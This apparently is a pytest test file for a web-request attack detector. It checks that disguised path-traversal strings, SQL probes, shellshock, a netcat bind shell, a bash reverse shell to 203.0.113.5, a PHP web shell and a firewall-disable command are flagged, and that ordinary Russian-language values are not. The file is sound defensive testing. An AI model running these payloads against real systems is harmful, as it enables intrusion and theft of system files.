"""v1.6: what lax decoders read into a path, column-counting probes, shellshock and reverse shells."""
from __future__ import annotations

import pytest

from aegis.shield.detectors import analyze, path_skeleton


def verdict(value: str):
    found = analyze([("query", "q", value)])
    return found.attack_type if found else None


@pytest.mark.parametrize("payload", [
    "..%c0%af..%c0%afetc/passwd",                     # overlong UTF-8 slash
    "%c0%ae%c0%ae%c1%9cboot.ini",                     # overlong dots, overlong backslash
    "%fc%80%80%80%80%ae%fc%80%80%80%80%ae%f0%80%80%afboot.ini",
    "..%25c0%25af..%25c0%25afetc/passwd",             # the same, encoded twice
    "?.%u2216?.%u2216boot.ini",                       # IIS %u, "set minus" as backslash, ? for a dot
    "..%01%uEFC8..%01%uEFC8etc%uEFC8passwd",           # control byte padding, best-fit slash
    "%c0.%c0.0x2fboot.ini",                           # literal 0x2f
    ".%2e%%35%%63.%2e%%35%%63etc%%35%%63passwd",       # double-nibble %5c
    "%%32%%65%%32%%65%c1%afetc%c1%afpasswd",          # double-nibble dots, low six bits of %c1%af
    "..%c0%qf..%c0%qfboot.ini",                       # broken escapes old decoders still read as a slash
])
def test_disguised_traversal(payload):
    assert verdict(payload) == "path_traversal"


@pytest.mark.parametrize("value", [
    "Что это?? / ну", "сортировка по цене?", "50% скидка на диваны", "100%хлопок", "C:\\Users\\docs\\file.txt",
    "https://site.kz/a/b?x=1&y=2", "%D0%BA%D1%83%D0%BF%D0%B8%D1%82%D1%8C", "версия 2.0?/3.0?", "0x2f — это слэш",
])
def test_ordinary_values_stay_ordinary(value):
    assert verdict(value) is None


def test_skeleton_only_when_there_is_something_to_unfold():
    assert path_skeleton("plain text") is None
    assert path_skeleton("..%c0%af") == "../"


@pytest.mark.parametrize("payload, kind", [
    ("ORDER BY 3--", "sqli"), ("1 GROUP BY 2#", "sqli"), ("WHERE 1=1 AND 1=0--", "sqli"), ("HAVING 1=0#", "sqli"),
    ("() { :;}; echo vulnerable", "command_injection"), ("nc -lvvp 4444 -e /bin/sh", "command_injection"),
    ("bash -i >& /dev/tcp/203.0.113.5/4444 0>&1", "command_injection"),
    ("<?php system($_GET['cmd']); ?>", "command_injection"), ("; netsh firewall set opmode disable", "command_injection"),
    ("{${phpinfo()}}", "code_injection"),
])
def test_new_probes(payload, kind):
    assert verdict(payload) == kind


@pytest.mark.parametrize("value", [
    "order by price", "сортировать по 3 колонке", "1=1 is true #math", "Rock or metal #1", "Хит продаж -- скидка",
    "netstat показывает порты", "{$price} тенге", "() => {}", "nc 4444 рулит",
])
def test_lookalikes_are_not_probes(value):
    assert verdict(value) is None
